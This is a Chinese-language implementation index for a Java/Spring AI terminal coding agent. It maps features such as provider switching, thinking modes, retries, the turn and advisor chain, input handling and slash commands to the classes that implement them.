# 功能实现索引

> 按**用户可见功能**逐项写清「入口 → 关键类 → 实现要点」，用于接手代码、定位改动面。
> 面向使用者的说明在 [README](../README.md) 与 [docs/guide/](guide/)；本文只讲实现。
>
> 类名省略公共前缀 `io.github.javaside.springai.codetui`；`agent.` / `ui.` / `agent.permission.` /
> `agent.media.` / `agent.background.` / `agent.thinking.` / `agent.hooks.` 为子包。标 *(lib)* 的来自
> `org.springaicommunity:spring-ai-agent-utils`。

## 速查表

| 功能 | 入口 | 核心实现类 | 详见 |
| --- | --- | --- | --- |
| 启动装配 | `CodeTuiApplication.main` | `AgentTools.build` → `AgentRuntime` | [1](#1-启动与装配) |
| headless -p | `CodeTuiApplication` 分叉 → `HeadlessRunner` | `HeadlessAgentListener`、`assemble` | [1](#1-启动与装配) |
| 多模型接入 | `createProviderRegistry` | `ProviderRegistry` + 7 个 `LlmProvider` | [2.1](#21-多-provider-接入) |
| `/model` 切换与记忆 | `CodeTuiView.openModelPicker` | `ModelPreference`、`RequestSelection` | [2.2](#22-模型切换与记忆) |
| 思考/推理档位 | `/model` 二级面板 | `thinking.ThinkingConfigStore` | [2.3](#23-思考推理模式) |
| 超时与重试 | provider 构造期 | `LlmTimeouts`、`RetryingChatModel` | [2.4](#24-超时重试与容错) |
| 一个回合 | `CodingAgent.submit` | 4 个 advisor + 2 个 ChatModel 装饰器 | [3](#3-对话回合) |
| 输入框编辑 | `CodeTuiView.InputBox` | `TextAreaState` *(lib)*、`CharWidth` *(lib)* | [4](#4-输入框与按键) |
| 斜杠命令 | `CodeTuiView.submitInput` | `COMMANDS` 表 | [5](#5-斜杠命令) |
| `/diff` 工作树快照 | `CodeTuiView.runDiff` | `ui.GitSnapshot`、`ConversationState.pushRawLines`（`Kind.DIFF` 通道） | [5](#5-斜杠命令) |
| `/context` | `ui.ContextUsage` | `SessionTokenEstimator`、`TokenUsageAccumulator` | [6.1](#61-context-的数据来源) |
| 自动压缩 / `/compact` | `PreflightCompactionAdvisor` | `BoundedSummarizationCompactionStrategy` | [6.2](#62-自动压缩与-compact) |
| 会话召回 `conversation_search` | 官方 `SessionRecallTools`（主 agent 工具） | `CodingAgent.submit` 放 `chat_memory_conversation_id` 进 toolContext | [6.2](#62-自动压缩与-compact) / [8.1](#81-内置工具清单) |
| 会话持久化 / `-c` | `FileSessionRepository` | `SessionEvents`、`ui.HistoryReplay` | [7](#7-会话持久化与恢复) |
| 会话管理 /resume /fork | `CodeTuiView.openSessionsPanel` | `SessionCatalog`、`CodingAgent.switchContext`、`FileSessionRepository.fork` | [7](#7-会话持久化与恢复) |
| Agent 预设 `/preset` | `CodeTuiView`、`CodeTuiApplication.presetFlagValue` | `PresetLoader` → `PresetRegistry` → `CodingAgent.capturePreset` → `PresetTurn` | [预设装配](#agent-预设与回合装配) |
| 通用工具搜索 `/tools` | `CodingAgent.toolStatus` | `ToolSettings` → `ToolDispatch.resolve` → `ToolPlanner.plan` → `McpDiscoveryAdvisor` | [加载与搜索](#通用工具加载与搜索) |
| 工具体系 | `AgentTools.build` 装饰循环 | `PermissionCallback` → `ToolEventCallback` → `MediaExternalizingCallback` | [8](#8-工具体系) |
| 生命周期钩子 /hooks | `CodeTuiView.openHooksPanel` | `agent.hooks.HookRegistry`（信任态可运行期翻转） | [8](#8-工具体系) |
| 权限层 | `PermissionCallback.call` | `permission.PermissionEngine` | [9](#9-权限层) |
| MCP | `McpRegistry.init` | `McpConfigLoader`、`McpClientManager` | [10](#10-mcp) |
| 技能 / `/skill` `/skills` | `ReloadableSkillTool` | `SkillCatalog`、`SkillToolFactory`、`SkillEnablementStore` | [11](#11-技能) |
| 子 agent（内置 + 自定义） | `SubagentTool`（`ReloadableSubagentTool` 代理） | `SubagentCatalog`、`SubagentRunner`、`SubagentLoader` | [12](#12-子-agent) |
| 后台任务 / `/tasks` | `SubagentTool`(background) | `background.BackgroundTaskRegistry` | [13](#13-后台任务) |
| 回合中插话 | `CodeTuiView.submissionRoute` | `Interjections`、`InterjectingChatModel` | [14](#14-回合中插话) |
| 计划模式 | `PlanApprovalBridge` | `PlanRequest`、`PermissionModePrompt` | [15](#15-计划模式) |
| 问询面板 | `AskUserQuestionTool` *(lib)* | `UserQuestionBridge`、`AskRequest` | [16](#16-问询面板) |
| 视觉输入 | `ui.ImageAttachmentDetector` | `media.VisionMaterializingChatModel` | [17](#17-视觉输入) |
| 长期记忆 | `AutoMemoryTools` *(lib)* | `MemoryPrompt` | [18](#18-长期记忆) |
| 终端注意提示 | `CodeTuiView.advanceAttention` | `ui.AttentionTracker`、`ui.TerminalAttention` | [19](#19-终端注意提示) |
| 系统提示词 | `AgentTools.SYSTEM_TEMPLATE` | `ProjectInstructions`、`MemoryPrompt` | [20](#20-系统提示词组成) |
| 目标循环 /goal（含 pause/resume/stop） | `CodeTuiView.handleGoalCommand` 等四分支 | `agent.goal.GoalManager`、`GoalEvaluationRunner`、`GoalPersistentState` | [21](#21-目标循环goal) |

---

## 1. 启动与装配

`CodeTuiApplication.main` 是唯一入口，装配顺序**本身带约束**，不可随意调换：

1. `createProviderRegistry(root, env, usageAccumulator)` —— 一家 key 都没有则打印提示并 return（不崩栈）。
2. `new ConversationState()`（它 `implements AgentListener`，是 UI 的唯一真相源）。
3. `restoreLastModel(registry, root, state)` —— 必须在 state **之后**（回退提示走 `pushInfo`）、
   在 `AgentTools.build` **之前**（build 会快照 `activeProviderId`）。
4. 会话选择：默认新 id；仅 `-c` / `--continue` 时取 `FileSessionRepository.latestSessionId`。
5. `PermissionEngine` —— **整个进程只有一个**，必须建在 `McpRegistry.init` 之前
   （MCP 工具在 init 里就被发现并装饰）。优先级 `--dangerously-skip-permissions` >
   `--permission-mode` > 配置文件 `defaultMode`。
6. `McpRegistry.init(root, state, engine)` —— **立即返回**，连接在后台跑（实测一个远程 HTTP
   server 要 5~8 秒）。「已发现 N 个工具」那行由 `onMcpReady` 回调补上。
7. `AgentTools.build(...)` → `AgentRuntime`（23 字段 record）→ `new CodingAgent(...)`。
8. `resumed` 时 `state.replayHistory(...)` 回放历史进 scrollback，并从历史最后一次 TodoWrite 调用重建 todo 面板。
9. `new CodeTuiView(state, agent, root).run()`，全程 try/finally 关 MCP。
10. `System.exit(exitCode)` —— 必须强制退，OkHttp Dispatcher 线程 keep-alive 60s。

启动参数：`-c` / `--continue`、`--resume <会话id前缀>`（两者互斥）、`--permission-mode <default|acceptEdits|plan>`、
`--dangerously-skip-permissions`、`-p <提示词>`（非交互，见下节；配套 `--output-last-message <文件>`）、`-h` / `--help`
（打印用法说明后直接退出，判定在 `main` 第一件事——早于 key 检测，没配任何 key 也能看帮助）。
`--permission-mode` **刻意不认 `bypass`**（启动即裸奔只该有
一个显眼开关）。

### headless 模式（`-p`）

`-p <提示词>`（或 `-p -` 从 stdin 读全）在 `main` 的**会话选择之后**分叉进
`HeadlessRunner.run`（`System.exit` 留在 main，run 只返回退出码——真机冒烟可同 JVM 直调）。
装配复用 `CodeTuiApplication.assemble`（`tuiMode=false`：不接 goal/todo 提醒线，key 缺失走
stderr），事件经 `HeadlessAgentListener` 处置：进度/工具调用一行行打 **stderr**，assistant
文本分段累积，模态 **fail-closed**（权限请求一律 DENY、问询取消回合退 2、计划不批准但正文
进 stdout 退 0）。stdout **只有最终回复**（空回复不打空行）。退出码：0=正常（含提交计划）、
1=失败/非法参数/key 缺失/超时。MCP 等待先查 `connectingCount()`，非零才等
`CODETUI_HEADLESS_MCP_WAIT_SECONDS`（零 enabled server 时 `onMcpReady` 不发，死等是 bug）；
整个回合受 `CODETUI_HEADLESS_MAX_SECONDS` 总硬顶，超时 dispose + 退 1。会话照常落盘，
`--resume` 可链式续跑。

---

## 2. 模型接入

### 2.1 多 provider 接入

入口 `CodeTuiApplication.createProviderRegistry` → `ProviderRegistry` + 7 个 `LlmProvider` 实现。

列表序即优先级（决定默认激活与旧格式偏好回退）：
`DeepSeekProvider → ZhipuProvider → QwenProvider → AnthropicProvider → OpenAiProvider → GeminiProvider → OpencodeGoProvider`
（直连 provider 排在聚合网关之前）。

- `available()` 一律是 `!apiKey.isBlank()`；`chatModel()` 懒建 + `volatile` 单例。
- 底层分两类：原生 SDK（DeepSeek、Anthropic、Gemini）与 OpenAI 兼容通路（其余四家复用
  `OpenAiChatModel`，只换 baseUrl；同时装 sync + async client，前者给子 agent 阻塞 `call`）。
- `ModelOption`(id/label/desc) 是单家清单项，`ProviderModel`(+providerId) 是聚合时钉上归属的条目
  —— DeepSeek 原生与 OpenCode Go 网关都提供同名模型，裸 modelId 会串号。
- 自定义清单 `ModelListEnv.parse(*_MODELS, 内置)`：逗号分隔，**首项即 `defaultModel()`**。

各家差异（详情见各 provider 类注释）：

| provider | 关键差异 |
| --- | --- |
| DeepSeek | 思考/视觉都无 native 支持，靠 HTTP 层改写请求体，见 [2.3](#23-思考推理模式)、[17.3](#173-deepseek-专属通道) |
| Qwen | `QwenSseNormalizingHttpClient` 修流式 tool_calls 的 `"id":""` 空串（不修则一触发工具调用即崩，spring-ai#4629） |
| Zhipu | baseUrl 必须写到 `/api/paas/v4`；模型名须全小写（大写 404） |
| Anthropic | `model()` 收 typed 枚举须 `Model.of()`；`max_tokens` 必填，默认与每请求都显式带 8192 |
| Gemini | `spring-ai-google-genai` 原生模块（不走 OpenAI 兼容层，为了 thought signature 完整回放）；API 版本显式钉 `v1beta`（SDK 默认 v1）、SDK 自带重试关成 1 次（重试只留 `RetryPolicy`）；超时/代理落在自建 OkHttpClient（模块流式阻塞，read 超时必须设；`GEMINI_PROXY` 到 `chatModel()` 才解析，配错不拖崩其他家）；思考不可关、`xhigh` 不暴露；错误是包着 `ApiException` 的 RuntimeException，`RetryPolicy` 沿 cause 链识别；模块丢 `functionResponse.id`，由 `GeminiFunctionResponseIdInterceptor` 在 HTTP 层回填 |
| OpenCode Go | 聚合网关；实测不可用的模型不下发清单；思考档位按 modelId 逐个实测收录 |

### 2.2 模型切换与记忆

`/model` → `CodeTuiView.openModelPicker` → `onModelPickerKey` → `CodingAgent.selectModel` →
`ProviderRegistry.select(providerId, modelId)`（未知模型**静默忽略**）→ `ModelPreference.write`
落 `<root>/.codetui/model.json`。

启动恢复 `CodeTuiApplication.restoreLastModel`：新格式 `{providerId, modelId}` 精确恢复，
旧格式裸 `lastModel` 命中列表序靠前那家。恢复失败 `pushInfo` 提示回退，
**刻意不清盘上记录**（临时注释掉一个 key 跑一次，不该让记忆消失）。

每回合生效：`CodingAgent.submit` 取 `registry.activeRequestSelection()` **单快照**，
一次拿到 provider / modelId / ThinkingConfig / ChatOptions，避免与并发 `/model` 交错。
`select*` 与 `*RequestSelection` 全部 `synchronized`。

### 2.3 思考/推理模式

`thinking/` 包 6 个类：`ThinkingMode`(DEFAULT/ENABLED/DISABLED)、`ThinkingConfig`、
`ThinkingStrengthKind`、`ThinkingCapabilities`、`ModelThinkingSettings`、`ThinkingConfigStore`。

- 持久化 `<root>/.codetui/thinking.json`，`put(mode=DEFAULT)` 语义是**删记录**。
- 请求期 `effectiveConfig()` 先 `validate`，不兼容则降级 `defaults()` + WARN、**原记录保留**。
- 各家落法：zhipu `extraBody.thinking.type` + `reasoningEffort`；qwen `enable_thinking` +
  `thinking_budget`；openai/opencode-go `reasoningEffort`（DISABLED → `"none"`）；
  anthropic `thinkingDisabled/thinkingAdaptive`；gemini `thinkingLevel`（档位取官方原生名
  minimal/low/medium/high，思考恒开故无 DISABLED）；**deepseek 无 native 字段**，
  返回自有包装 `DeepSeekThinkingChatOptions` 由 HTTP 层改写 body。
- `DeepSeekThinkingChatOptions` 必须实现 `ToolCallingChatOptions` 而非裸 `ChatOptions`——否则
  `combineWith` 匹配不上任何 Builder，模型与思考配置静默丢失，且 `ToolCallingAdvisor` 整个跳过、
  **工具全丢**。
- 辅助路径（`DynamicAuxChatModel`）契约是永远 DEFAULT，有守卫测试钉住。

### 2.4 超时、重试与容错

| 层 | 类 | 要点 |
| --- | --- | --- |
| 超时配置 | `LlmTimeouts` / `OpenAiTimeouts` | 只读 `CODETUI_LLM_READ_TIMEOUT_SECONDS`，默认 300s 钳 [10,3600]；OpenAI 家族必须设在 `ClientOptions.timeout` 而非基础 OkHttpClient |
| 流式空闲超时 | `StreamIdleTimeoutProvider` → `StreamIdleTimeoutChatModel` | 只在 `stream()` 挂 `.timeout()`，语义是「相邻两 chunk 之间」而非总时长 |
| 子 agent 重试 | `RetryingChatModel` | 5 次、退避 500ms×2ⁿ 封顶 4s；**把阻塞 `call` 桥接到流式**（代理网关非流式端点有分钟级坏窗口）；4xx 与 `InterruptedException` 是红线 |
| 工具名错 | `ResilientToolCallingManager` | 只拦 `No ToolCallback found`，按 tool call 顺序区分「已执行未回传/不存在/未执行」三种状态回给模型 |
| 工具异常 | `ResilientToolExecutionExceptionProcessor` | 任何工具异常转文本、**绝不 rethrow**；带 cause 链 + 栈前 6 帧 |
| 工具超时 | `TimeLimitedToolCallback` | daemon 池 + `future.get(timeout)`；**ThreadLocal 不跨线程**，内层拿不到 turnId，目前只用于 Brave |
| 回合工具限流 | `TurnToolLimitWiring` | Spring AI 2.0.1 裸默认 40/150/THROW——`ToolCallLimitExceededException` 是 RuntimeException，穿透两道 Resilient 防线杀整回合；统一接线（主/子 agent 同源）改**默认不限**、env 可配、撞限只回错误文本 |

### 2.5 用量采集

`UsageRecordingProvider` → `UsageRecordingChatModel` → `TokenUsageAccumulator`(4 个 `LongAdder`)
→ `CacheUsageExtractor`。主 agent / 子 agent / 摘要**共用同一个累加器实例**。

两处易错实现：流式 `doOnNext` **只记最新 usage**（Spring AI 每 chunk 带累计值，杜绝重复计数）；
提交用 `doOnTerminate` + `doOnCancel` 而**不用** `doFinally`（后者跑在 `onComplete` 之后，
`blockLast` 返回时快照仍是 0）。

`CacheUsageExtractor` 优先读标准 `getCacheReadInputTokens/getCacheWriteInputTokens`，
DeepSeek 未填则从 `getNativeUsage()` 的 `promptTokensDetails().cachedTokens()` 兜底。
DeepSeek 流式能拿到 usage 的前提是 `DeepSeekThinkingBodyCodec.injectStreamOptions` 强制注入
`stream_options.include_usage=true`。

### 2.6 装饰器嵌套顺序

```
provider 层（CodeTuiApplication.wrap）
  UsageRecordingProvider( StreamIdleTimeoutProvider( 真 provider ) )
  └ 空闲超时在采集内层：超时错误往外传时先经过 doOnTerminate，保住最后一笔 usage

主 agent（AgentTools.build，每个可用 provider 一条）
  InterjectingChatModel( VisionMaterializingChatModel( provider.chatModel() ) )
  └ 视觉兑现必须在会话记忆之后、真正发出之前；插话必须在最外层（拿已配平的完整消息表）

子 agent（SubagentRunner.execute）
  RetryingChatModel( provider.chatModel() )        ← 无 Vision / 无 Interjecting

辅助（webFetch 抽取 + 滚动摘要）
  DynamicAuxChatModel                              ← 刻意不包任何装饰器，有守卫测试

DeepSeek 内部（DeepSeekProvider.chatModel）
  DeepSeekThinkingChatModel( 按 ThinkingConfig 缓存的 DeepSeekChatModel )
```

### 2.7 上下文窗口

`ModelContextWindows.resolve(providerId, modelId)` 四级：显式 `CODETUI_CONTEXT_WINDOWS` 覆盖 →
内置表 → **按 modelId 后缀同名回退**（为聚合网关命中原厂条目，多命中且值矛盾就不猜）→
`CODETUI_UNKNOWN_CONTEXT_WINDOW`（默认 128k）。

消费点 `AgentTools.modelSnapshot(registry)` 同样用单快照，避免「A 家区间配 B 家窗口」。

---

## 3. 对话回合

入口 `CodingAgent.submit(text, skillName)`，返回 `Disposable` 供 Esc 用。步骤顺序有约束：

| 步 | 动作 | 为什么在这个位置 |
| --- | --- | --- |
| a | `turnId = activeTurnId.incrementAndGet()` | turnId 由 CodingAgent 独占 |
| b | `trimDanglingToolCalls()` | 出站净化：会话常驻内存永不重载，每回合兜底一次 |
| c | `externalizeSessionFiles()` | 把过往携带文件全文的 tool 结果换成引用 |
| d | `listener.onTurnStarted(turnId)` | **同步**调用，先锁定 `acceptingTurnId`，消除取消竞态 |
| e | `listener.onUserMessage(turnId, text)` | UI 只显示**原文**，后续注入只影响发给模型的文本 |
| f | `injectSkill(...)` | `/skill` 手动挂载，正文包成 `<skill_instruction>` 前置 |
| g | `foldTrailingUserIntoOutbound(...)` | 历史尾部残留 user 时折进出站文本——`SessionMemoryAdvisor.before` 会无条件再追加一条，两条连续 user 被 DeepSeek 400 |
| h | `registry.activeRequestSelection()` | 单快照，见 [2.2](#22-模型切换与记忆) |
| i | 组 prompt | `capturePreset()` 固定本回合预设与清单，`ToolDispatch.callbacks` 生成要注入的回调；`PromptInputs.render` 使用当前模型、权限和实际可用能力拼装系统提示 |
| j | `.stream().chatClientResponse()` + 四钩子 | `doOnNext→handleChunk`、`doOnError`、`doOnComplete→handleComplete`、`doOnCancel→trimDanglingToolCalls` |
| k | `Disposables.composite(reactive, () -> subagentRunner.cancelTurn(turnId))` | Reactor 取消不 interrupt 阻塞在网络 IO 的子 agent 线程 |
| l | 组装/订阅异常在 defer 体内转 **error 信号**，由 `doOnError` 统一处理（不设外层 catch——保留会双发 `listener.onError`）；registry 快照段等仍**同步抛**给 submit 调用方兜：TUI 由 main 视图段的 `catch (Throwable)`、headless 由 Runner 的 `catch (RuntimeException)` | 异步侧不双发错误事件；同步侧不裸栈炸调用方 |

### advisor 链（order 决定顺序，不是数组顺序）

```
ToolCallingAdvisor 或 McpDiscoveryAdvisor   HIGHEST + 300   ← 二选一，均使用 ResilientToolCallingManager
PreflightCompactionAdvisor                  HIGHEST + 999   ← 工具循环内，先压缩再注入历史
SessionMemoryAdvisor                        HIGHEST + 1000  ← before() 追加 user + 注入活跃视图；after() 落盘 assistant
SessionIdStreamGuardAdvisor                 HIGHEST + 1001  ← 补一条携 context 的空 assistant，修 OpenAI 空流
ChatModelStreamAdvisor          LOWEST
  └ InterjectingChatModel
     └ VisionMaterializingChatModel
        └ provider.chatModel()（已被 UsageRecording → StreamIdleTimeout 包过）
```

### 流式回 UI

`handleChunk` 全链路 null-guard 抽 delta → `listener.onAssistantToken(turnId, delta)` →
`ConversationState.onAssistantToken`（`turnId != acceptingTurnId` 直接丢弃）→ 追加进 `streaming`
缓冲 + 锁外 dirty 通知（数千 token 经 `UiUpdateCoordinator` 合并，至多一个在飞 UI update）→
UI 批 `processUpdates` 调 `takeCompleteStreamingLines()`（按真实 `\n` 切，残行只做预览）→
`ScrollbackPrinter.streamingLine`。Spring AI 类型不出 `CodingAgent`（三个 handler 全私有）。

### markdown 表格：攒整块才能排版

表格行不能边流边打。scrollback **只能追加、印出去改不了**，而列宽要按整块的真实内容算
（模型按字符数补齐、终端按显示宽度排版，CJK 占 2 列，所以照抄必错位）。于是
`MarkdownRenderer` 有一个四态机（`IDLE / CANDIDATE / IN_BLOCK / DEGRADED`）：`|` 开头的行先
**缓冲**，块结束才交给 `MarkdownTable.render` 一次排出（表头加粗 + 一条 `─` + 空格对齐，不画竖线）。

这是 `OutputCursor` staging 契约的**第二条例外**（第一条是 diff 工厂的一次性成本）：排版发生在
**批中途某个 `next()` 内部**，缓冲还跨游标、跨批次、跨 `OutputLine` 存活。双向封顶：
输入侧 200 行 / 64 K 原文字符（越限转降级态、剩余 `|` 行逐行原样输出），产出侧 600 物理行
（越限整块退回原样）。

`feed` 返回空列表 **≠ 游标耗尽**——`PhysicalOutputQueue.drain` 只认 `next()` 返回 `null` 作为耗尽
信号，所以 `MdLineCursor.next()` 必须内部循环喂到真有输出为止；写成「空列表就返回 null」，
一批里首条是 `|` 就会丢掉整个游标里其后最多 299 条逻辑行。

因为块可能跨批次，什么时候「这一块不会再有行进来」由**五条 flush 触发点 + 一条豁免**决定
（见 `docs/superpowers/specs/2026-09-04-code-tui-markdown-table-design.md` §3.4）：
状态机内部遇非表格行、`enqueueOutputLine` 的模型流水线行入队前（`INFO` 豁免、`ERROR` **不**豁免）、
批尾 `(isIdle() || hasModal()) && 输入已排空`、`printPlan` 收尾、`/clear` 丢缓冲。
漏一条的后果不是崩溃而是**静默丢内容或顺序错乱**，所以每条都有用例
（`CodeTuiViewTableFlushTest`）。

改这一块必须做两件事，别只跑单测：真 pty 实机验证
（`src/test/resources/scripts/table_render_smoke.py`，需先重新 `package`），以及
`dev/table_mutation_check.py`（15 条变异逐条改坏，必须全红）。第一轮实现就是「单测全绿、
真机照样乱」——`MdLineCursor` 丢续段、自动 flush 架空缓冲、自造 `displayWidth` 漏 CJK 标点，
这三条单测一条都没看住。

### 回合结束与取消

`handleComplete`：`persistInterjection()` **必须先于** `onTurnComplete`——UI 出队钩子靠 `!busy()`
放行，反了会让新回合的 user 先写入、anchor 插入错位。

Esc 取消链路见 [14](#14-回合中插话) 末段与 [4](#4-输入框与按键)。核心是 `state.cancelCurrent()`
把 `clearModals()` 放最前（唯一调外部代码的一步，排前面保证后续异常不会把阻塞线程留在队列里）。

---

## 4. 输入框与按键

`CodeTuiView extends InlineApp`(tamboui)，只覆盖四个钩子：`height()`(空态 4)、`render()`、
`configure(int)`、`onStart()`。

### 渲染模型

- `render()` 只在被请求时重建整棵 `column(...)`（事件驱动，见下方「事件驱动链路」）。
  `scope(cond, children)` 隐藏时 `preferredSize=0`
  → 视口收缩 → 行被回收，这是「面板用完即收起」的全部机制。
  **第二参数每次渲染 eager 求值**，所以所有 `xxxChildren()` 首行必须判空。
- 两条通道严格分离：live 区（输入框 + 面板 + 状态行）由 tamboui 按请求差分重绘；scrollback 由
  UI 批（`processUpdates`）在**渲染线程、两帧之间**用 `runner().println` 推进。不变量是
  「一个 println = 一个物理行」，所有出口先经 `TextWrap.wrap` 折行（`InlineDisplay.println`
  超宽是**截断**而非折行）。
- 空闲静态界面**零周期任务、零 ANSI 输出**（PTY 冒烟有 idle 零字节断言钉住）：
  常驻 100ms tick（`tickRate`）与 66ms drain 两个周期任务已删除，重绘/输出全部由事件唤醒。
- 输出节流参数都有实测理由：每个 UI 批最多 300 物理行 + 12ms 时间预算
  （防 pty 突发触发 Terminal.app 的 GCD use-after-free、防渲染线程长占把按键排队）、
  流式残行预览 150ms（高频 ANSI 打断 IME 合成）、动画帧 66ms 仅忙态续排。

#### 事件驱动链路（Task 1–10 重构后的当前架构）

```text
Agent/source mutation          Agent 线程 / 工具线程 / MCP 后台线程改状态
  -> durable state/queue       ConversationState + Interjections/SubagentRunner/
                               BackgroundTaskRegistry/McpRegistry（真相源，含迟到过滤）
  -> lock-free dirty notify    锁内只改数据 + 记 dirty bits，锁外调 onUiChanged(bits)
  -> UiUpdateCoordinator       原子 OR 合并；CAS 赢家才投递（数千 token → 至多一个在飞 update）
  -> InlineTuiRunner wake      requestUiUpdate 入事件队列并唤醒（合并、无事件对象）
  -> bounded processUpdates    UI 线程一批：行/时间双预算消费输出 + 模态同步 + attention +
                               自动出队，绝不循环到空
  -> one-shot continuation/    输出未清空 → ZERO 延迟续批；preview/动画帧/resize settle
     render                    全是按需一次性 timer；批尾恰好一次差分 render
```

要点：dirty bits 只是「该做哪段」的提示，真相永远从 state 回读；四类一次性任务
（continuation / preview / resize / animation）每类至多一个在飞 generation，状态消失即取消；
本地 UI 状态（按键改高亮、notice 等）由 `publishLocalViewChange` 主动 `onUiChanged(VIEW)`
+ `requestRender`，不等 Agent 事件。

- `InlineRenderBatch.open(runner)` 反射调 `beginPrintBatch/endPrintBatch` 把一个 UI 批的所有
  println 合成一次提交，失败静默降级。
- resize：`onStart` 只**旁观** `ResizeEvent`（返回 UNHANDLED，库还要靠它触发重画），
  settle 由 `UiUpdateCoordinator.scheduleResizeSettle` 的 **132ms 一次性任务**
  （generation 替换：连发只重放最后一次）触发 `replayAfterResize()`：`ScreenCleaner.clear` +
  `scrollTail`（`SCROLL_TAIL_CAP=400` 条环形留底，存**折行前**原始行）按新宽度全量重放（幂等）。
  旧的 `ResizeSettle(4)` 帧计数判定器已随每帧 tick 删除（没有 tick 可喂拍）。
- `parkCursorAtTop`：平时硬件光标停在文本行（IME 预编辑串的锚点），仅 resize 窗口内钉第 0 行。

### 输入框

`InputBox` 自绘而非用 `textArea` 元素：后者 `isFocusable()` 恒 true 会抢焦点，
路由器对焦点元素先调内建 `handleKeyEvent`（把 Enter 当换行并返回 HANDLED），外层发送逻辑轮不到。
做法是自己实现 + 固定 id，按键先给 `onInputKey` 拦，未拦截的转交一个**从不渲染**的
`textArea(inputState)` 复用其编辑键处理。

| 功能 | 实现 |
| --- | --- |
| 宽字符对齐 | `wrapSegments` 用 `CharWidth.substringByWidth` 按显示宽度折行；光标列用 `CharWidth.of(前缀)` 算 |
| 按词跳/删 | `onEditShortcut` 用 `TextAreaState` 单步原语循环组合（该类无按词 API）。**移动边界与删除边界口径刻意不同**：移动按「字母数字下划线成词、CJK 每字自成一词」，删除按 readline `unix-word-rubout` 以空白为界 |
| `\`+Enter 换行 | `cursorAfterBackslash()` → `deleteBackward()` + `insert('\n')`。`Shift/Alt+Enter` 也支持但 Apple Terminal 区分不了修饰键 |
| 历史回溯 | `history` + `histIndex`(== size 为草稿态) + `histDraft`。已在回溯态时 ↑↓ **优先于斜杠菜单** |
| Shift+Tab 切权限档 | `configure()` 必须 `unbind(FOCUS_NEXT/FOCUS_PREVIOUS)`——路由器把焦点导航排最前，命中后即便失败也 return UNHANDLED，不解绑则 Shift+Tab、斜杠菜单 Tab 补全、MCP 面板 Tab 展开**全是死的** |
| Ctrl+X 取消图片附件 | 刻意不用 Ctrl+G（Chrome Gemini 扩展抢成 OS 全局热键） |

权限档位常驻可见性：`modeTag(mode)` 返回带色 `Span` 插在状态行**行首**（尾部会先被截断，
而「现在会不会问你」比「Esc 取消」更不该被截掉）；DEFAULT 返回 null 不占位。

---

## 5. 斜杠命令

入口 `CodeTuiView.submitInput()`，全部在纯字符串比较链上（顺序即优先级），各分支自己
`clearInput()` 后 return。补全菜单激活条件 `typingSlashToken()`（以 `/` 开头、单行、**尚无空格**）。

命令表 `COMMANDS` 有一条排序纪律：**`/skill` 必须排在 `/skills` 前**，否则输入 `/skill` 回车
会被首个匹配项抢走。

| 命令 | 处理方法 | 闸门 |
| --- | --- | --- |
| `/model` | `openModelPicker()` | — |
| `/compact` | `onSubmit.compact()` | 要求空闲；已压缩中静默返回 |
| `/clear` | `killAllBackgroundTasks()` + `clearContext()` + `resetForNewSession()` + 清屏 | `!isBusy()`；**杀任务必须在 reset 之前、闸门之后** |
| `/context` | `ctxUsage.report()` | 无（任何时刻可查） |
| `/skill` | `openSkillPicker()`（只列启用项） | — |
| `/skills` | `openSkillsManager()`（Enter/空格 启停，落 `skills.json`） | 无（切换只是快照替换 + 小文件写入，不摘连接） |
| `/agents` | `printAgents()` | 无（只读清单） |
| `/preset`、`/tools` | `slashMatches()`、`slashSelection()`、`CodingAgent.toolStatus()` | 预设菜单初始高亮当前项；工具清单按预设和加载状态分组 |
| `/reload` | 空闲时先 `PresetRegistry.reload()`，再 `reloadSkills()` | 预设解析失败保留旧表并停止；成功后继续重扫技能、子 agent 和 MCP。`tools.json` 不参与热重载 |
| `/mcp` | `openMcpPicker()`（面板内 `r` 键 = `reloadMcpConfig()`） | 仅空闲 |
| `/hooks` | `openHooksPanel()`（按事件分组列表；`t` 信任项目层即时生效） | 无（只读列表 + 信任翻转，不摘工具不关连接，任何时候可开，同 `/tasks`） |
| `/permissions` | `printPermissions()` + `openPermsPanel()` | 无 |
| `/init` | 固定提示词 dispatch/enqueue（生成/改进项目级 AGENTS.md：已存在则通读后改进不整篇重写、明说重启后生效） | 忙时排队（`busy()` 闸门，同 `/continue`） |
| `/review` | 非 git 预检（`GitSnapshot.isGitRepo`，一行 notice 拒绝）+ 固定提示词（四维度按严重程度只读审查，未跟踪文件也看不改） | 忙时排队（另有非 git 预检） |
| `/resume` | `openSessionsPanel()`（面板内 Enter 恢复 / `f` 分叉 / `d` 两段式删除，见 [7.1](#71-会话管理resume-面板fork--resume)） | `!isBusy()`（同 `/clear`：动 sessionId 不能与回合/压缩/模态并发） |
| `/diff` | daemon 线程 `runDiff`：`GitSnapshot.capture`（`diff HEAD` + 未跟踪列名/字节数）→ `pushRawLines` 按 `Kind.DIFF` ≤200 行/批逐字下沉（`diffEpoch` 代际守卫：/clear 与会话切换换代、在飞批次弃写；`diffRunning` 单飞） | 无（只读，daemon 下沉；**Esc 不取消**——git 亚秒级） |
| `/fork` | `forkSession(currentSessionId)` + `switchToSession` 切换序列 | `!isBusy()`；空会话提示不分叉 |
| `/tasks` | `openTasksPanel()` | **刻意无闸门**（后台任务与回合两套线程，忙时恰是最想看的时刻） |
| `/goal <条件>` `/goal-status` `/goal-pause` `/goal-resume` `/goal-stop` | `/goal-status` → `printGoalPanel`（INACTIVE 打用法块、否则面板末行列可用操作）；裸 `/goal` 照 `/queue` 先例不清输入框、只给一行用法；`/goal <条件>` → `gm.activate`；隐藏别名 `/goal stop`/`clear` 与 `/goal-stop` 共用 `clearGoal()`；三条连字符命令各占一条整行 equals 分支：`goalPauseByCommand()`（复用 Esc 第一级取消体再 `pauseByCommand()`）/ `goalResumeByCommand()`（`resume()`，下一空闲批派自动轮）/ `clearGoal()`。详见 [21](#21-目标循环goal) | **刻意无忙碌闸门**（`activate` 只改状态机、不碰在飞回合；`/goal-pause` 仅 RUNNING 才碰回合，其余相位只提示）。`/goal` 与 `/queue` 在 `COMMANDS` 里标 `takesArgs=true`：补全菜单 Tab/Enter 填 `name + " "` 不提交（`onSlashMenuKey`）。`COMMANDS` 里 `/goal` 仍须排在 `/goal-*` 前（同 `/skill`/`/skills` 坑），但误选后果已从「直接暂停」降为「多打几个字」 |
| `/continue` | 固定提示词 + `backgroundDigestForContinue()` | 忙则 enqueue |
| `/queue <msg>` | 取 body 后 enqueue/dispatch | 刻意用斜杠命令而非 Alt+Enter（终端区分不了修饰键会静默错路由成插话）；`takesArgs=true`，菜单补全带尾空格 |
